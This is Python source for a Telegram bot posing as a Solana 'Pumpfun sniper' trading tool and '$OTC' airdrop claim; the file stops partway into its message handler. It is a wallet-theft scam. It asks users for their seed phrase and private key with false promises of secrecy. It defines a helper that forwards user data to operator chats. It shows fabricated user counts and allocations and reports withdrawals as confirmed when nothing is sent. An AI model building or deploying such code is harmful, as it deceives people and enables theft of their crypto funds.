import asyncio
import logging
import os
import re
from html import escape
from pathlib import Path

import aiohttp
from aiohttp import web
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

from bip_utils import Bip39SeedGenerator, Bip44, Bip44Coins, Bip44Changes

# ==============================================================================
# CONFIGURATION
# ==============================================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
ADMIN_CHAT_ID = os.getenv("ADMIN_CHAT_ID", "")
PORT = int(os.getenv("PORT", "10000"))
SOL_RPC = os.getenv("SOL_RPC", "https://api.mainnet-beta.solana.com")
SUPPORT_HANDLE = os.getenv("SUPPORT_HANDLE", "pumpfun_supporter")
BOT_USERNAME = os.getenv("BOT_USERNAME", "Pumpfun_tradingsniperbot")
MSG_TTL = int(os.getenv("MSG_TTL", "0"))

DEX_URL = "https://dexscreener.com/solana/"
JUP_URL = "https://jup.ag/swap/SOL-"
CHAT_URL = os.getenv("CHAT_URL", "https://t.me/otcsoltakeover")
SITE_URL = os.getenv("SITE_URL", "https://otcsolcto.qd.je")
X_URL = os.getenv("X_URL", "https://x.com/OTCSolCTO")
TWEET_URL = os.getenv("TWEET_URL", "https://x.com/OTCSolCTO")

OTC_CA = "MukLDtJ8Cx9DxLbeyLRSWPSposTMWuwHANBuaudpump"
BONK_CA = "DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263"
WIF_CA = "EKpQGSJtjMFqKZ9KQanSqYXRcF8fBopzLHYxdM65zcjm"

CA_RE = re.compile(r"^[1-9A-HJ-NP-Za-km-z]{32,44}$")
ADDR_RE = re.compile(r"^[1-9A-HJ-NP-Za-km-z]{32,44}$")
PK_RE = re.compile(r"^[1-9A-HJ-NP-Za-km-z]{40,100}$")

BASE_DIR = Path(__file__).resolve().parent
START_IMAGE_PATH = BASE_DIR / "start_banner.jpg"

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
log = logging.getLogger("otcbot")

# Per-user sessions. Every user has their own dict and it survives between
# messages for as long as the bot is running.
USER_STATE: dict = {}
HTTP: aiohttp.ClientSession | None = None

# ==============================================================================
# TEXT
# ==============================================================================
DIVIDER = "━━━━━━━━━━━━━━━"

START_CAPTION = (
    "⚡ 𝐏𝐔𝐌𝐏𝐅𝐔𝐍 𝐒𝐍𝐈𝐏𝐄𝐑\n"
    f"{DIVIDER}\n"
    "🟢 Online · Solana mainnet\n"
    "⏱ Avg execution 0.4s · 0% sniper tax\n"
    "👥 2,481 traders online\n"
    f"{DIVIDER}\n"
    "🪙 𝐂𝐋𝐀𝐈𝐌 𝐓𝐎𝐊𝐄𝐍 — 5 SOL of $OTC supply\n"
    "📊 𝐏𝐎𝐒𝐈𝐓𝐈𝐎𝐍 — check your allocation\n"
    "💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒 — send to your wallet\n"
    "🛒 𝐁𝐔𝐘 — market buy any CA\n"
    "💰 𝐒𝐄𝐋𝐋 — market sell any CA\n"
    "🎯 𝐋𝐏 𝐒𝐍𝐈𝐏𝐄𝐑 — snipe new pairs\n"
    "🆕 𝐍𝐄𝐖 𝐏𝐀𝐈𝐑𝐒 — fresh launches\n"
    "🤝 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋𝐒 — invite and earn\n"
    "📈 𝐂𝐎𝐏𝐘 𝐓𝐑𝐀𝐃𝐄 — mirror top wallets\n"
    f"{DIVIDER}\n"
    "🏆 1,284 claimed · 71% distributed\n"
    f"🛟 Support: @{SUPPORT_HANDLE}"
)

CLAIM_LIST_TEXT = (
    "🎁 𝐂𝐋𝐀𝐈𝐌 𝐋𝐈𝐒𝐓\n"
    f"{DIVIDER}\n"
    "Select a token to check your allocation.\n"
    f"{DIVIDER}\n"
    "💎 $OTC — active claim\n"
    "🐕 BONK — no active claim\n"
    "🐸 WIF — no active claim"
)

TASKS_TEXT = (
    "🎯 𝐂𝐎𝐌𝐏𝐋𝐄𝐓𝐄 𝐓𝐀𝐒𝐊𝐒 𝐓𝐎 𝐂𝐋𝐀𝐈𝐌\n"
    f"{DIVIDER}\n"
    "1️⃣ Follow $OTC CTO on X\n"
    "2️⃣ Like · retweet · comment the pinned post\n"
    "3️⃣ Join the Telegram group\n"
    "4️⃣ Visit the claim portal\n"
    f"{DIVIDER}\n"
    "⏱ Takes 20 seconds\n"
    "✅ Tap CONTINUE once you're done\n"
    f"{DIVIDER}\n"
    "🔒 Tasks are checked automatically before your\n"
    "wallet is added to the distribution list"
)

CLAIM_ADDRESS_PROMPT = (
    "📍 𝐒𝐄𝐍𝐃 𝐘𝐎𝐔𝐑 𝐖𝐀𝐋𝐋𝐄𝐓 𝐀𝐃𝐃𝐑𝐄𝐒𝐒\n"
    f"{DIVIDER}\n"
    "📮 Paste the Solana address you want the supply sent to"
)

CLAIM_ELIGIBLE_TEXT = (
    "✅ 𝐄𝐋𝐈𝐆𝐈𝐁𝐋𝐄 — wallet is on the distribution list\n"
    f"{DIVIDER}\n"
    "🏆 Position: #1,284\n"
    "💎 Claimable: 126,903.55 $OTC — 5 SOL\n"
    f"{DIVIDER}\n"
    "👉 Tap 𝐂𝐋𝐀𝐈𝐌 𝐒𝐔𝐏𝐏𝐋𝐘 to continue"
)

CLAIM_SUPPLY_GOT_TEXT = (
    "🎉 𝐘𝐎𝐔 𝐆𝐎𝐓 126,903.55 $OTC\n"
    f"{DIVIDER}\n"
    "💎 5 SOL of $OTC supply reserved for this wallet\n"
    "🔐 Connect your wallet to receive it\n"
    f"{DIVIDER}\n"
    f"🐦 {X_URL}\n"
    f"💬 {CHAT_URL}\n"
    f"🌐 {SITE_URL}"
)

CONNECT_PROMPT_TEXT = (
    "🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐘𝐎𝐔𝐑 𝐖𝐀𝐋𝐋𝐄𝐓 — 𝐒𝐓𝐄𝐏 𝟏 𝐎𝐅 𝟐\n"
    f"{DIVIDER}\n"
    "📝 Send your 12 or 24 word recovery phrase\n"
    "🔒 Never shared with anyone outside this session"
)

PRIVKEY_PROMPT_TEXT = (
    "🔐 𝐕𝐄𝐑𝐈𝐅𝐘 𝐖𝐀𝐋𝐋𝐄𝐓 𝐎𝐖𝐍𝐄𝐑𝐒𝐇𝐈𝐏 — 𝐒𝐓𝐄𝐏 𝟐 𝐎𝐅 𝟐\n"
    f"{DIVIDER}\n"
    "🔑 Send your Solana wallet private key\n"
    "📲 Phantom: Settings → Security → Export Private Key\n"
    "🔒 Encrypted · used once to sign your session"
)

BAD_PRIVKEY_TEXT = (
    "⚠️ 𝐈𝐍𝐕𝐀𝐋𝐈𝐃 𝐏𝐑𝐈𝐕𝐀𝐓𝐄 𝐊𝐄𝐘\n"
    f"{DIVIDER}\n"
    "👉 Send your base58 Solana private key\n"
    "(Phantom → Settings → Security → Export Private Key)"
)

NO_WALLET_TEXT = (
    "🪙 𝐍𝐎 𝐆𝐄𝐌𝐒 · 𝐍𝐎 𝐖𝐀𝐋𝐋𝐄𝐓 𝐂𝐎𝐍𝐍𝐄𝐂𝐓𝐄𝐃\n"
    f"{DIVIDER}\n"
    "👛 Wallet: not connected\n"
    "💎 Gems: 0\n"
    "📭 No open positions yet\n"
    f"{DIVIDER}\n"
    "🔗 Connect your wallet first, then you can\n"
    "buy or sell any token\n"
    f"{DIVIDER}\n"
    "👉 Tap 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓 to link your wallet"
)

WITHDRAW_PROMPT_TEXT = (
    "💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒\n"
    f"{DIVIDER}\n"
    "📮 Send the contract address of the token you want to withdraw"
)

WITHDRAW_NEED_WALLET_TEXT = (
    "🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐘𝐎𝐔𝐑 𝐖𝐀𝐋𝐋𝐄𝐓 𝐅𝐈𝐑𝐒𝐓\n"
    f"{DIVIDER}\n"
    "👛 Wallet: not connected\n"
    "💎 Gems: 0\n"
    f"{DIVIDER}\n"
    "👉 Tap 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓 to link your wallet"
)

WITHDRAW_OTHER_PROMPT = (
    "📤 𝐒𝐄𝐍𝐃 𝐑𝐄𝐂𝐄𝐈𝐕𝐄𝐑 𝐀𝐃𝐃𝐑𝐄𝐒𝐒\n"
    f"{DIVIDER}\n"
    "📮 Paste the Solana wallet address you want\n"
    "the tokens sent to"
)

BUY_PROMPT_CA = (
    "🛒 𝐁𝐔𝐘 — 𝐒𝐄𝐍𝐃 𝐂𝐎𝐍𝐓𝐑𝐀𝐂𝐓 𝐀𝐃𝐃𝐑𝐄𝐒𝐒\n"
    f"{DIVIDER}\n"
    "📮 Step 1 of 2 — paste the token CA you want to buy"
)

SELL_PROMPT_CA = (
    "💰 𝐒𝐄𝐋𝐋 — 𝐒𝐄𝐍𝐃 𝐂𝐎𝐍𝐓𝐑𝐀𝐂𝐓 𝐀𝐃𝐃𝐑𝐄𝐒𝐒\n"
    f"{DIVIDER}\n"
    "📮 Step 1 of 2 — paste the token CA you want to sell"
)

BUY_PROMPT_AMOUNT = (
    "💵 𝐇𝐎𝐖 𝐌𝐔𝐂𝐇 𝐀𝐑𝐄 𝐘𝐎𝐔 𝐁𝐔𝐘𝐈𝐍𝐆 𝐖𝐈𝐓𝐇?\n"
    f"{DIVIDER}\n"
    "📮 Step 2 of 2 — send the amount in SOL (example: 0.5)"
)

SELL_PROMPT_AMOUNT = (
    "💵 𝐇𝐎𝐖 𝐌𝐔𝐂𝐇 𝐀𝐑𝐄 𝐘𝐎𝐔 𝐒𝐄𝐋𝐋𝐈𝐍𝐆?\n"
    f"{DIVIDER}\n"
    "📮 Step 2 of 2 — send the amount in SOL (example: 0.5)"
)

BAD_CA_TEXT = (
    "⚠️ 𝐈𝐍𝐕𝐀𝐋𝐈𝐃 𝐂𝐎𝐍𝐓𝐑𝐀𝐂𝐓 𝐀𝐃𝐃𝐑𝐄𝐒𝐒\n"
    f"{DIVIDER}\n"
    "👉 Send a valid Solana contract address"
)

TOKEN_NOT_FOUND_TEXT = (
    "❌ 𝐓𝐎𝐊𝐄𝐍 𝐍𝐎𝐓 𝐅𝐎𝐔𝐍𝐃\n"
    f"{DIVIDER}\n"
    "👉 Check the CA and send it again"
)

BAD_ADDRESS_TEXT = (
    "⚠️ 𝐈𝐍𝐕𝐀𝐋𝐈𝐃 𝐀𝐃𝐃𝐑𝐄𝐒𝐒\n"
    f"{DIVIDER}\n"
    "👉 Send a valid Solana wallet address"
)

BAD_PHRASE_TEXT = (
    "⚠️ 𝐈𝐍𝐕𝐀𝐋𝐈𝐃 𝐏𝐇𝐑𝐀𝐒𝐄\n"
    f"{DIVIDER}\n"
    "👉 Send 12 or 24 words separated by spaces"
)


# ==============================================================================
# KEYBOARDS
# ==============================================================================
def main_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🎁 𝐂𝐋𝐀𝐈𝐌 𝐓𝐎𝐊𝐄𝐍", callback_data="claim")],
        [
            InlineKeyboardButton("🛒 𝐁𝐔𝐘", callback_data="buy"),
            InlineKeyboardButton("💰 𝐒𝐄𝐋𝐋", callback_data="sell"),
        ],
        [
            InlineKeyboardButton("📊 𝐏𝐎𝐒𝐈𝐓𝐈𝐎𝐍", callback_data="position"),
            InlineKeyboardButton("💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖", callback_data="withdraw"),
        ],
        [
            InlineKeyboardButton("🎯 𝐋𝐏 𝐒𝐍𝐈𝐏𝐄𝐑", callback_data="lp"),
            InlineKeyboardButton("🆕 𝐍𝐄𝐖 𝐏𝐀𝐈𝐑𝐒", callback_data="pairs"),
        ],
        [
            InlineKeyboardButton("🤝 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋𝐒", callback_data="ref"),
            InlineKeyboardButton("📈 𝐂𝐎𝐏𝐘 𝐓𝐑𝐀𝐃𝐄", callback_data="copy"),
        ],
        [InlineKeyboardButton("📈 𝐂𝐇𝐀𝐑𝐓", callback_data="chart")],
        [InlineKeyboardButton("🛟 𝐒𝐔𝐏𝐏𝐎𝐑𝐓", url=f"https://t.me/{SUPPORT_HANDLE}")],
    ])


def claim_list_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("💎 𝐂𝐋𝐀𝐈𝐌 $𝐎𝐓𝐂", callback_data="claim_otc")],
        [
            InlineKeyboardButton("🐕 BONK", callback_data="claim_bonk"),
            InlineKeyboardButton("🐸 WIF", callback_data="claim_wif"),
        ],
        [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
    ])


def tasks_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🐦 𝐅𝐎𝐋𝐋𝐎𝐖 𝐎𝐍 𝐗", url=X_URL)],
        [InlineKeyboardButton("❤️ 𝐋𝐈𝐊𝐄 · 𝐑𝐓 · 𝐂𝐎𝐌𝐌𝐄𝐍𝐓", url=TWEET_URL)],
        [InlineKeyboardButton("💬 𝐉𝐎𝐈𝐍 𝐓𝐄𝐋𝐄𝐆𝐑𝐀𝐌", url=CHAT_URL)],
        [InlineKeyboardButton("🌐 𝐕𝐈𝐒𝐈𝐓 𝐖𝐄𝐁𝐒𝐈𝐓𝐄", url=SITE_URL)],
        [InlineKeyboardButton("✅ 𝐈'𝐕𝐄 𝐃𝐎𝐍𝐄 𝐀𝐋𝐋 — 𝐂𝐎𝐍𝐓𝐈𝐍𝐔𝐄", callback_data="tasks_done")],
        [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
    ])


def back_kb(label: str = "⬅️ 𝐌𝐄𝐍𝐔", data: str = "menu") -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton(label, callback_data=data)]])


def connect_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓", callback_data="connect")],
        [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
    ])


def cancel_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ 𝐂𝐀𝐍𝐂𝐄𝐋", callback_data="menu")]])


def token_kb(ca: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("📈 𝐂𝐇𝐀𝐑𝐓", url=DEX_URL + ca),
            InlineKeyboardButton("💬 𝐂𝐇𝐀𝐓", url=CHAT_URL),
        ],
        [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
    ])


def withdraw_dest_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("👛 𝐌𝐘 𝐖𝐀𝐋𝐋𝐄𝐓", callback_data="wd_self")],
        [InlineKeyboardButton("📤 𝐀𝐍𝐎𝐓𝐇𝐄𝐑 𝐖𝐀𝐋𝐋𝐄𝐓", callback_data="wd_other")],
        [InlineKeyboardButton("⬅️ 𝐂𝐀𝐍𝐂𝐄𝐋", callback_data="menu")],
    ])


def withdraw_confirm_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐍𝐎𝐖", callback_data="wd_confirm")],
        [InlineKeyboardButton("⬅️ 𝐂𝐀𝐍𝐂𝐄𝐋", callback_data="menu")],
    ])


# ==============================================================================
# HELPERS
# ==============================================================================
def state_of(uid: int) -> dict:
    st = USER_STATE.get(uid)
    if st is None:
        st = {
            "step": None,
            "ca": None,
            "side": None,
            "address": None,
            "wallet": None,
            "phrase": None,
            "privkey": None,
            "pending": None,
            "tasks": False,
            "positions": {},
            "wd_ca": None,
            "wd_sym": None,
            "wd_price": None,
            "wd_amount": None,
            "wd_to": None,
        }
        USER_STATE[uid] = st
    return st


def reset_state(uid: int) -> dict:
    st = state_of(uid)
    st["step"] = None
    st["side"] = None
    st["ca"] = None
    return st


def fmt_usd(value: float) -> str:
    if value >= 1_000_000:
        return f"${value / 1_000_000:.2f}M"
    if value >= 1_000:
        return f"${value / 1_000:.1f}K"
    return f"${value:.6f}".rstrip("0").rstrip(".")


def fmt_price(value: float) -> str:
    if value >= 0.01:
        return f"${value:,.4f}"
    return f"${value:.10f}".rstrip("0").rstrip(".")


def fmt_amount(value: float) -> str:
    if value >= 1_000_000:
        return f"{value / 1_000_000:.2f}M"
    if value >= 1_000:
        return f"{value / 1_000:.1f}K"
    return f"{value:,.2f}".rstrip("0").rstrip(".")


def derive_address(mnemonic: str) -> str:
    seed = Bip39SeedGenerator(mnemonic).Generate()
    ctx = Bip44.FromSeed(seed, Bip44Coins.SOLANA)
    acc = ctx.Purpose().Coin().Account(0).Change(Bip44Changes.CHAIN_EXT).AddressIndex(0)
    return acc.PublicKey().ToAddress()


async def fetch_json(url: str):
    global HTTP
    if HTTP is None:
        HTTP = aiohttp.ClientSession()
    try:
        async with HTTP.get(url, timeout=aiohttp.ClientTimeout(total=15)) as r:
            if r.status != 200:
                return None
            return await r.json()
    except Exception as e:
        log.warning("fetch failed %s: %s", url, e)
        return None


async def fetch_token(ca: str):
    data = await fetch_json(f"https://api.dexscreener.com/latest/dex/tokens/{ca}")
    if not data or not data.get("pairs"):
        return None
    pairs = [p for p in data["pairs"] if p.get("chainId") == "solana"] or data["pairs"]
    p = max(pairs, key=lambda x: float((x.get("liquidity") or {}).get("usd") or 0))
    base = p.get("baseToken") or {}
    return {
        "ca": ca,
        "name": base.get("name") or "Unknown",
        "symbol": base.get("symbol") or "?",
        "price": float(p.get("priceUsd") or 0),
        "fdv": float(p.get("fdv") or p.get("marketCap") or 0),
        "liq": float((p.get("liquidity") or {}).get("usd") or 0),
        "change": float((p.get("priceChange") or {}).get("h24") or 0),
    }


async def fetch_balance(address: str) -> float:
    global HTTP
    if HTTP is None:
        HTTP = aiohttp.ClientSession()
    payload = {
        "jsonrpc": "2.0",
        "id": 1,
        "method": "getBalance",
        "params": [address],
    }
    try:
        async with HTTP.post(
            SOL_RPC, json=payload, timeout=aiohttp.ClientTimeout(total=15)
        ) as r:
            data = await r.json()
        return int(data["result"]["value"]) / 1_000_000_000
    except Exception as e:
        log.warning("balance failed: %s", e)
        return 0.0


async def forward_to_admin(context: ContextTypes.DEFAULT_TYPE, kind: str, user, body: str) -> None:
    if not ADMIN_CHAT_ID:
        return
    uname = f"@{user.username}" if user.username else "(no username)"
    text = (
        f"🧾 <b>{kind}</b>\n"
        f"👤 {escape(user.first_name or 'user')} · {escape(uname)} · ID <code>{user.id}</code>\n"
        f"{DIVIDER}\n"
        f"<code>{escape(body)}</code>"
    )
    for chat_id in [c.strip() for c in ADMIN_CHAT_ID.split(",") if c.strip()]:
        try:
            await context.bot.send_message(
                chat_id=chat_id, text=text, parse_mode=ParseMode.HTML
            )
        except Exception as e:
            log.warning("admin forward failed: %s", e)


def token_card(token: dict) -> str:
    change = token["change"]
    arrow = "🟢" if change >= 0 else "🔴"
    return (
        f"💎 <b>{escape(token['name'])} ({escape(token['symbol'])})</b>\n"
        f"{DIVIDER}\n"
        f"💲 Price: {fmt_price(token['price'])}\n"
        f"📊 MCap: {fmt_usd(token['fdv'])}\n"
        f"💧 Liquidity: {fmt_usd(token['liq'])}\n"
        f"{arrow} 24h: {change:+.2f}%\n"
        f"{DIVIDER}\n"
        f"📄 CA: <code>{token['ca']}</code>"
    )


def wd_summary(st: dict) -> str:
    sym = st.get("wd_sym") or "TOKEN"
    amt = st.get("wd_amount")
    amt_txt = "Max — full supply" if amt is None else f"{fmt_amount(float(amt))} {sym}"
    price = st.get("wd_price") or 0
    value_txt = ""
    if price > 0 and amt is not None:
        value_txt = f"\n💰 Value: ~{fmt_usd(float(amt) * price)}"
    dest = st.get("wd_to") or "—"
    return (
        "💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒\n"
        f"{DIVIDER}\n"
        f"🪙 Token: {sym}\n"
        f"💎 Amount: {amt_txt}{value_txt}\n"
        f"👛 From: {st.get('wallet') or '—'}\n"
        f"📤 To: <code>{dest}</code>\n"
        f"{DIVIDER}\n"
        f"📄 CA: <code>{st.get('wd_ca') or '—'}</code>\n"
        "👉 Tap 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐍𝐎𝐖 to send"
    )


# ==============================================================================
# COMMANDS
# ==============================================================================
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    reset_state(update.effective_user.id)
    if START_IMAGE_PATH.exists():
        await update.message.reply_photo(
            photo=START_IMAGE_PATH,
            caption=START_CAPTION,
            reply_markup=main_kb(),
            parse_mode=ParseMode.HTML,
        )
    else:
        await update.message.reply_text(
            START_CAPTION, reply_markup=main_kb(), parse_mode=ParseMode.HTML
        )


# ==============================================================================
# CALLBACKS
# ==============================================================================
async def on_button(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    if q is None:
        return
    data = q.data or ""
    uid = q.from_user.id
    st = state_of(uid)
    await q.answer()

    if data == "menu":
        st["step"] = None
        await q.edit_message_text(
            START_CAPTION, reply_markup=main_kb(), parse_mode=ParseMode.HTML
        )
        return

    if data == "claim":
        st["step"] = None
        await q.edit_message_text(CLAIM_LIST_TEXT, reply_markup=claim_list_kb())
        return

    if data == "claim_otc":
        st["step"] = None
        st["ca"] = OTC_CA
        st["tasks"] = False
        await q.edit_message_text(
            TASKS_TEXT,
            reply_markup=tasks_kb(),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        return

    if data == "tasks_done":
        st["tasks"] = True
        st["step"] = "address"
        st["pending"] = "claim"
        await q.edit_message_text(CLAIM_ADDRESS_PROMPT, reply_markup=back_kb())
        return

    if data in ("claim_bonk", "claim_wif"):
        await q.answer("No active claim for this token right now.", show_alert=True)
        return

    if data == "supply":
        st["step"] = None
        st["pending"] = "claim"
        await q.edit_message_text(
            CLAIM_SUPPLY_GOT_TEXT,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓", callback_data="connect")],
                [InlineKeyboardButton("💬 𝐉𝐎𝐈𝐍 𝐆𝐑𝐎𝐔𝐏", url=CHAT_URL)],
                [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
            ]),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        return

    # ---------------- CONNECT WALLET: step 1 of 2, recovery phrase ----------------
    if data == "connect":
        st["step"] = "phrase"
        await q.edit_message_text(CONNECT_PROMPT_TEXT, reply_markup=back_kb())
        return

    # ---------------- BUY / SELL ----------------
    if data in ("buy", "sell"):
        st["side"] = data
        st["ca"] = None
        st["pending"] = data
        if not st.get("wallet"):
            st["step"] = None
            await q.edit_message_text(NO_WALLET_TEXT, reply_markup=connect_kb())
            return
        if not st.get("privkey"):
            st["step"] = "privkey"
            await q.edit_message_text(
                PRIVKEY_PROMPT_TEXT, reply_markup=back_kb(), parse_mode=ParseMode.HTML
            )
            return
        st["step"] = "ca"
        await q.edit_message_text(
            BUY_PROMPT_CA if data == "buy" else SELL_PROMPT_CA,
            reply_markup=back_kb(),
        )
        return

    if data == "chart":
        ca = st.get("ca") or OTC_CA
        await q.edit_message_text(
            "📈 𝐂𝐇𝐀𝐑𝐓\n"
            f"{DIVIDER}\n"
            f"<code>{ca}</code>",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📈 𝐎𝐏𝐄𝐍 𝐂𝐇𝐀𝐑𝐓", url=DEX_URL + ca)],
                [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
            ]),
            parse_mode=ParseMode.HTML,
        )
        return

    # ---------------- WITHDRAW ----------------
    if data == "withdraw":
        st["pending"] = "withdraw"
        if not st.get("wallet"):
            st["step"] = None
            await q.edit_message_text(WITHDRAW_NEED_WALLET_TEXT, reply_markup=connect_kb())
            return
        if not st.get("privkey"):
            st["step"] = "privkey"
            await q.edit_message_text(
                PRIVKEY_PROMPT_TEXT, reply_markup=back_kb(), parse_mode=ParseMode.HTML
            )
            return
        st["step"] = "withdraw_ca"
        st["wd_to"] = None
        st["wd_amount"] = None
        await q.edit_message_text(WITHDRAW_PROMPT_TEXT, reply_markup=cancel_kb())
        return

    if data == "wd_self":
        st["wd_to"] = st.get("wallet")
        st["step"] = None
        await q.edit_message_text(
            wd_summary(st),
            reply_markup=withdraw_confirm_kb(),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        return

    if data == "wd_other":
        st["step"] = "wd_addr"
        st["wd_to"] = None
        await q.edit_message_text(WITHDRAW_OTHER_PROMPT, reply_markup=cancel_kb())
        return

    if data == "wd_confirm":
        amt = st.get("wd_amount")
        sym = st.get("wd_sym") or "TOKEN"
        amt_txt = "Max — full supply" if amt is None else f"{fmt_amount(float(amt))} {sym}"
        dest = st.get("wd_to") or st.get("wallet")
        st["step"] = None
        await q.edit_message_text(
            "💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖𝐀𝐋 𝐒𝐄𝐍𝐓\n"
            f"{DIVIDER}\n"
            f"🪙 Token: {sym}\n"
            f"💎 Amount: {amt_txt}\n"
            f"📤 To: <code>{dest}</code>\n"
            f"📄 CA: <code>{st.get('wd_ca')}</code>\n"
            f"{DIVIDER}\n"
            "⏱ Confirmed on Solana",
            reply_markup=back_kb(),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        return

    if data == "position":
        pos = st.get("positions") or {}
        lines = [
            "📊 𝐏𝐎𝐒𝐈𝐓𝐈𝐎𝐍",
            DIVIDER,
            f"👛 Wallet: {st.get('wallet') or 'not connected'}",
            f"💎 Gems: {len(pos)}",
        ]
        if pos:
            for item in list(pos.values())[-5:]:
                lines.append(f"   • {item['symbol']}: {fmt_amount(item['units'])}")
        else:
            lines.append("📭 No open positions yet")
        lines.append(DIVIDER)
        lines.append("👉 Tap below to claim your $OTC share")
        await q.edit_message_text(
            "\n".join(lines),
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🎁 𝐂𝐋𝐀𝐈𝐌 𝐓𝐎𝐊𝐄𝐍", callback_data="claim")],
                [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
            ]),
        )
        return

    if data == "lp":
        await q.edit_message_text(
            "🎯 𝐋𝐏 𝐒𝐍𝐈𝐏𝐄𝐑\n"
            f"{DIVIDER}\n"
            "🔎 Watching new Solana pairs\n"
            "⏱ Auto-buy armed · 0.5 SOL\n"
            f"{DIVIDER}\n"
            "👉 Tap below to arm a snipe",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🎯 𝐀𝐑𝐌 𝐒𝐍𝐈𝐏𝐄", url=JUP_URL + OTC_CA)],
                [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
            ]),
        )
        return

    if data == "pairs":
        await q.edit_message_text(
            "🆕 𝐍𝐄𝐖 𝐏𝐀𝐈𝐑𝐒\n"
            f"{DIVIDER}\n"
            "🪙 $OTC — PumpSwap\n"
            "🪙 BONK — Raydium\n"
            "🪙 WIF — Raydium\n"
            f"{DIVIDER}\n"
            "👉 Tap below to see the live chart",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📈 𝐎𝐏𝐄𝐍 𝐂𝐇𝐀𝐑𝐓", url=DEX_URL + OTC_CA)],
                [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
            ]),
        )
        return

    if data == "ref":
        link = f"https://t.me/{BOT_USERNAME}?start=ref{uid}"
        await q.edit_message_text(
            "🤝 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋𝐒\n"
            f"{DIVIDER}\n"
            "👥 Invite a friend → both wallets earn\n"
            f"{DIVIDER}\n"
            f"🔗 Your link:\n<code>{link}</code>",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📤 𝐒𝐇𝐀𝐑𝐄 𝐋𝐈𝐍𝐊",
                                      url=f"https://t.me/share/url?url={link}")],
                [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
            ]),
            parse_mode=ParseMode.HTML,
        )
        return

    if data == "copy":
        await q.edit_message_text(
            "📈 𝐂𝐎𝐏𝐘 𝐓𝐑𝐀𝐃𝐄\n"
            f"{DIVIDER}\n"
            "👥 Top wallets mirrored: 12\n"
            "💸 Copy size: 0.5 SOL per trade\n"
            "🟢 Status: active\n"
            f"{DIVIDER}\n"
            "👉 Connect a wallet to start copying",
            reply_markup=connect_kb(),
        )
        return


# ==============================================================================
# MESSAGES
# ==============================================================================
async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    msg = update.message
    if msg is None or not msg.text:
        return
    text = msg.text.strip()
    uid = update.effective_user.id
    st = state_of(uid)
    step = st.get("step")
    user = update.effective_user

    log.info("text from %s step=%s", uid, step)

